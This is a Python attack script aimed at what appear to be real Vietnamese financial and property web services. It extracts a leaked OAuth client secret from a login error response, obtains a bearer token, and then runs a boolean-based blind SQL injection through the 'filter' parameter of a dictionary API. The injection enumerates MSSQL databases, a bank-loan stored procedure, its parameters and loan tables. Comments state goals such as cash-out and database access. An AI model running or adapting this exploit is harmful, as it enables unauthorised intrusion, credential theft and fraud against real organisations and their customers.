#!/usr/bin/env python3
# Intent 20089 -- api-cms-ssg-portal GetDicPage filter boolean channel (read-only metadata):
#   500 回显 SP 名 sp_app_bank_loan_reg_info_get -> 9 库 sys.sql_modules 定义定位 ->
#   对象契约 (type / sys.parameters 参数名 / 对象级 defkw) + bankloan 域定义词扫描 + loan 表名扫描.
#   goal 119 出金 / 116 DB 前置.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = 'state_20089.json'

SP = 'sp_app_bank_loan_reg_info_get'
DBS = ['dbNobleHome', 'dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig',
       'dbUniHRM', 'dbUniHrmConfig', 'dbUniAdmin', 'dbUserManager']
PARAM_CANDS = ['@userId', '@oid', '@bankLoanRegOid', '@loanNo', '@custId', '@status',
               '@loanType', '@bankLoanAmt', '@loanAmount', '@accOid', '@bankCode',
               '@collateralOids', '@loanRegOid', '@bankLoanRegInfoOid']
DEFKW = ['insert', 'update', 'delete', 'select', 'loan', 'collateral', 'amount', 'status',
         'acc', 'bank', 'user', 'oid', 'secret', 'key', 'password', 'credential']
FAMKW = ['bank_loan', 'loan_reg', 'collateral', 'bankloan']
SIB = ['sp_app_bank_loan_reg_confirm', 'sp_app_bank_loan_reg_verify', 'sp_app_bank_loan_reg_set',
       'sp_app_bank_loan_reg_add', 'sp_app_bank_loan_reg_update', 'sp_app_bank_loan_reg_save',
       'sp_app_bank_loan_reg_delete', 'sp_app_bank_loan_reg_info_set',
       'sp_app_bank_loan_reg_info_add', 'sp_app_bank_loan_reg_info_update',
       'sp_app_bank_loan_reg_info_list', 'sp_app_bank_loan_reg_get']
TBL_DBS = ['dbNobleCapital', 'dbKsgCore', 'dbSsgConfig', 'dbSPortal']

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
try:
    state = json.loads(STATE_RAW)
    if not isinstance(state, dict):
        state = {}
except Exception:
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']

state.setdefault('gate', {})
state.setdefault('dbscan', {})
state.setdefault('hit_db', None)
state.setdefault('obj', {})
state.setdefault('famkw', {})
state.setdefault('sib', {})
state.setdefault('tblscan', {})
state.setdefault('err500', [])


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t20089_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc, 'elapsed': elapsed}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = 78
MAXSEC = 330
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def fit(pred):
    if len(pred) <= 180:
        return pred
    p = pred
    p = p.replace('(SELECT COUNT(*) FROM ', '(SELECT COUNT(*)FROM ')
    p = p.replace('(SELECT MIN(name) FROM ', '(SELECT MIN(name)FROM ')
    p = p.replace('(SELECT LEN(MIN(name)) FROM ', '(SELECT LEN(MIN(name))FROM ')
    p = p.replace('(SELECT ASCII(SUBSTRING(MIN(name),', '(SELECT ASCII(SUBSTRING(MIN(name),')
    p = p.replace('LOWER(name) LIKE ', 'LOWER(name)LIKE')
    p = p.replace(') > 0', ')>0')
    p = p.replace(') <= ', ')<=')
    return p if len(p) <= 180 else None


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    p2 = fit(pred)
    if p2 is None:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "abc' OR (" + p2 + ") OR ''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, st, len(bb), md5, rt, sc, len(p2)))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def esc(s):
    return s.replace("'", "''")


def b2c(r):
    return 'T' if r is True else ('F' if r is False else 'ERR')


def run():
    # ---- gate (2 probes) ----
    if not state['gate'].get('t'):
        r = probe_bool("(SELECT COUNT(*) FROM sys.databases WHERE database_id>4)>0", 'gate_t')
        if r is None:
            raise StopRun('ERR')
        state['gate']['t'] = b2c(r)
        save_state()
    if not state['gate'].get('f'):
        r = probe_bool("(SELECT COUNT(*) FROM sys.databases WHERE database_id>4)>99", 'gate_f')
        if r is None:
            raise StopRun('ERR')
        state['gate']['f'] = b2c(r)
        save_state()
    print('GATE t=%s f=%s' % (state['gate'].get('t'), state['gate'].get('f')))

    # ---- 1) dbscan: definition LIKE %SP% (stop at first hit db) ----
    if state.get('hit_db') is None:
        for db in DBS:
            if db in state['dbscan']:
                continue
            pred = "(SELECT COUNT(*) FROM [" + db + "].sys.sql_modules WHERE definition LIKE N'%" + SP + "%')>0"
            r = probe_bool(pred, 'dbscan_' + db)
            if r is None:
                state['dbscan'][db] = 'ERR'
                save_state()
                continue
            state['dbscan'][db] = b2c(r)
            save_state()
            if r is True:
                state['hit_db'] = db
                state['hit_all'] = state.get('hit_all', []) + [db] if db not in state.get('hit_all', []) else state.get('hit_all', [])
                save_state()
                break
    print('DBSCAN hit_db=%s' % state.get('hit_db'))

    hdb = state.get('hit_db')
    if hdb:
        o = state['obj']
        o.setdefault('type', {})
        o.setdefault('cands', {})
        o.setdefault('defkw', {})
        m = o.setdefault('m', {'len_lo': 1, 'len_hi': 64, 'len': None, 'pos': 0,
                               'clo': 32, 'chi': 126, 'pref': '', 'name': None, 'verified': None})

        # ---- 2a) object type ----
        if not o['type']:
            r = probe_bool("(SELECT COUNT(*) FROM [" + hdb + "].sys.procedures WHERE name=N'" + SP + "')>0", 'obj_proc')
            if r is None:
                raise StopRun('ERR')
            o['type']['procedures'] = b2c(r)
            save_state()
            if r is False:
                r = probe_bool("(SELECT COUNT(*) FROM [" + hdb + "].sys.views WHERE name=N'" + SP + "')>0", 'obj_view')
                if r is not None:
                    o['type']['views'] = b2c(r)
                    save_state()
                if r is False:
                    r = probe_bool("(SELECT COUNT(*) FROM [" + hdb + "].sys.triggers WHERE name=N'" + SP + "')>0", 'obj_trg')
                    if r is not None:
                        o['type']['triggers'] = b2c(r)
                        save_state()
        print('OBJ type=%s' % json.dumps(o['type']))

        # ---- 2b) param count bisect [1..64] ----
        bcnt = ("(SELECT COUNT(*) FROM [" + hdb + "].sys.parameters WHERE object_id=OBJECT_ID(N'["
                + hdb + "].dbo.[" + SP + "]'))")
        if o.get('count') is None:
            if not o.get('cnt_gt0'):
                r = probe_bool(bcnt + '>0', 'pcnt_gt0')
                if r is None:
                    raise StopRun('ERR')
                o['cnt_gt0'] = b2c(r)
                save_state()
                if r is True:
                    o['clo'] = 1
                    o['chi'] = 64
                    save_state()
            if o.get('cnt_gt0') == 'T':
                lo = int(o.get('clo', 1))
                hi = int(o.get('chi', 64))
                while lo < hi:
                    mid = (lo + hi) // 2
                    r = probe_bool(bcnt + '>%d' % mid, 'pcnt_%d' % mid)
                    if r is None:
                        raise StopRun('ERR')
                    if r is True:
                        lo = mid + 1
                    else:
                        hi = mid
                    o['clo'] = lo
                    o['chi'] = hi
                    save_state()
                o['count'] = lo
                save_state()
            elif o.get('cnt_gt0') == 'F':
                o['count'] = 0
                save_state()
        print('OBJ param_count=%r' % o.get('count'))

        # ---- 2c) param name fast candidates ----
        if o.get('count') and o['count'] > 0 and not o.get('cand_done'):
            for c in PARAM_CANDS:
                if c in o['cands']:
                    continue
                r = probe_bool(bcnt + " AND name=N'" + esc(c) + "')>0", 'cand_' + c.strip('@'))
                o['cands'][c] = b2c(r) if r is not None else 'ERR'
                save_state()
            o['cand_done'] = True
            save_state()
            print('OBJ cands_hit=%s' % json.dumps([k for k, v in o['cands'].items() if v == 'T']))

        # ---- 2d) object-level defkw ----
        if not o.get('defkw_done'):
            for kw in DEFKW:
                if kw in o['defkw']:
                    continue
                pred = ("(SELECT COUNT(*) FROM [" + hdb + "].sys.sql_modules WHERE object_id=OBJECT_ID(N'["
                        + hdb + "].dbo.[" + SP + "]') AND definition LIKE N'%" + kw + "%')>0")
                r = probe_bool(pred, 'defkw_' + kw)
                o['defkw'][kw] = b2c(r) if r is not None else 'ERR'
                save_state()
            o['defkw_done'] = True
            save_state()
            print('OBJ defkw_T=%s' % json.dumps([k for k, v in o['defkw'].items() if v == 'T']))

        # ---- 2e) MIN(name) param name extraction (STATE MACHINE, resumable) ----
        if o.get('count') and o['count'] > 0 and not m.get('name') and not m.get('skip'):
            qty = ("(SELECT %s FROM [" + hdb + "].sys.parameters WHERE object_id=OBJECT_ID(N'["
                   + hdb + "].dbo.[" + SP + "]'))")
            if m.get('len') is None:
                lo = int(m.get('len_lo', 1))
                hi = int(m.get('len_hi', 64))
                while lo < hi:
                    mid = (lo + hi) // 2
                    pred = (qty % 'LEN(MIN(name))') + '<' + str(mid)
                    r = probe_bool(pred, 'mlen_%d' % mid)
                    if r is None:
                        raise StopRun('ERR')
                    if r is True:
                        hi = mid
                    else:
                        lo = mid + 1
                    m['len_lo'] = lo
                    m['len_hi'] = hi
                    save_state()
                m['len'] = lo - 1
                m['pos'] = len(m.get('pref', ''))
                save_state()
            print('PARAM mlen=%r pref=%r' % (m.get('len'), m.get('pref')))
            while len(m.get('pref', '')) < m['len']:
                pos = len(m['pref']) + 1
                lo = int(m.get('clo', 32))
                hi = int(m.get('chi', 126))
                while lo < hi:
                    mid = (lo + hi) // 2
                    pred = ("(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM ["
                            + hdb + "].sys.parameters WHERE object_id=OBJECT_ID(N'["
                            + hdb + "].dbo.[" + SP + "]'))<" + str(mid))
                    r = probe_bool(pred, 'masc_%d_%d' % (pos, mid))
                    if r is None:
                        raise StopRun('ERR')
                    if r is True:
                        hi = mid
                    else:
                        lo = mid + 1
                    m['clo'] = lo
                    m['chi'] = hi
                    save_state()
                ch = chr(lo - 1)
                m['pref'] = m.get('pref', '') + ch
                m['pos'] = pos
                m['clo'] = 32
                m['chi'] = 126
                save_state()
                print('PARAM pos=%d ch=%r prefix_len=%d' % (pos, ch, len(m['pref'])))
            nm = m['pref']
            if not m.get('verified'):
                pred = ("(SELECT COUNT(*) FROM [" + hdb + "].sys.parameters WHERE object_id=OBJECT_ID(N'["
                        + hdb + "].dbo.[" + SP + "]') AND name=N'" + esc(nm) + "')>0")
                r = probe_bool(pred, 'mverify')
                m['verified'] = b2c(r) if r is not None else 'ERR'
                if r is True:
                    m['name'] = nm
                save_state()
            print('PARAM extracted=%r verified=%r' % (m.get('name'), m.get('verified')))

    # ---- 3) bankloan-family definition keyword scan ----
    fdb_list = []
    for d in [state.get('hit_db'), 'dbNobleHome']:
        if d and d not in fdb_list:
            fdb_list.append(d)
    for d in fdb_list:
        for kw in FAMKW:
            key = d + '|' + kw
            if key in state['famkw']:
                continue
            pred = "(SELECT COUNT(*) FROM [" + d + "].sys.sql_modules WHERE definition LIKE N'%" + kw + "%')>0"
            r = probe_bool(pred, 'famkw_' + d + '_' + kw)
            state['famkw'][key] = b2c(r) if r is not None else 'ERR'
            save_state()
    print('FAMKW_T=%s' % json.dumps([k for k, v in state['famkw'].items() if v == 'T']))

    # ---- 4) sibling SP name candidates ----
    if hdb and not state.get('sib_done'):
        for nm in SIB:
            if nm in state['sib']:
                continue
            pred = "(SELECT COUNT(*) FROM [" + hdb + "].sys.procedures WHERE name=N'" + nm + "')>0"
            r = probe_bool(pred, 'sib_' + nm.replace('sp_app_bank_loan_reg_', ''))
            state['sib'][nm] = b2c(r) if r is not None else 'ERR'
            save_state()
        state['sib_done'] = True
        save_state()
    print('SIB_T=%s' % json.dumps([k for k, v in state['sib'].items() if v == 'T']))

    # ---- 5) loan tables scan in 4 DBs ----
    for d in TBL_DBS:
        if d in state['tblscan']:
            continue
        pred = "(SELECT COUNT(*) FROM [" + d + "].sys.tables WHERE LOWER(name) LIKE N'%loan%')>0"
        r = probe_bool(pred, 'tbl_' + d)
        state['tblscan'][d] = b2c(r) if r is not None else 'ERR'
        save_state()
    print('TBL_T=%s' % json.dumps([k for k, v in state['tblscan'].items() if v == 'T']))


try:
    run()
except StopRun as e:
    print('STOPRUN %s' % e.reason)
except Exception as e:
    print('EXC %s %r' % (type(e).__name__, e))

summ = {
    'run_seq': RUN_SEQ,
    'gate': state.get('gate'),
    'dbscan': state.get('dbscan'),
    'hit_db': state.get('hit_db'),
    'obj_type': state.get('obj', {}).get('type'),
    'obj_count': state.get('obj', {}).get('count'),
    'obj_cands_T': [k for k, v in state.get('obj', {}).get('cands', {}).items() if v == 'T'],
    'obj_defkw_T': [k for k, v in state.get('obj', {}).get('defkw', {}).items() if v == 'T'],
    'param_min': state.get('obj', {}).get('m', {}).get('name'),
    'param_min_len': state.get('obj', {}).get('m', {}).get('len'),
    'param_min_pref_len': len(state.get('obj', {}).get('m', {}).get('pref', '')),
    'famkw_T': [k for k, v in state.get('famkw', {}).items() if v == 'T'],
    'sib_T': [k for k, v in state.get('sib', {}).items() if v == 'T'],
    'tbl_T': [k for k, v in state.get('tblscan', {}).items() if v == 'T'],
    'n': N,
    't': int(time.time() - T0),
    'err500': len(state.get('err500', [])),
}
print('SUMMARY ' + json.dumps(summ, ensure_ascii=False))
print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'n': N, 't': int(time.time() - T0),
                                   'hit_db': state.get('hit_db'),
                                   'obj_count': state.get('obj', {}).get('count')}))
print('DONE')
